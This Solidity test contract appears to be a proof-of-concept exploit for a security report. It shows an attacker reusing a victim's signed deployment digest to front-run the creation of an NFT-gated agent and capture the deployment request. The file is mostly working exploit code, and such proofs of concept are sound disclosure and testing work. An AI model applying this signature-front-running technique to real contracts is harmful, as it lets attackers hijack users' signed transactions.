// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("frontrun-nft-agent");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), serverURL, sig, 1);

        bytes32 attackerReq = blueprint.getLatestDeploymentRequestID(attacker);
        bytes32 victimReq = blueprint.getLatestDeploymentRequestID(victim);

        assertTrue(attackerReq != bytes32(0), "attacker did not capture deployment");
        assertEq(victimReq, bytes32(0), "victim still owns deployment");
    }
}
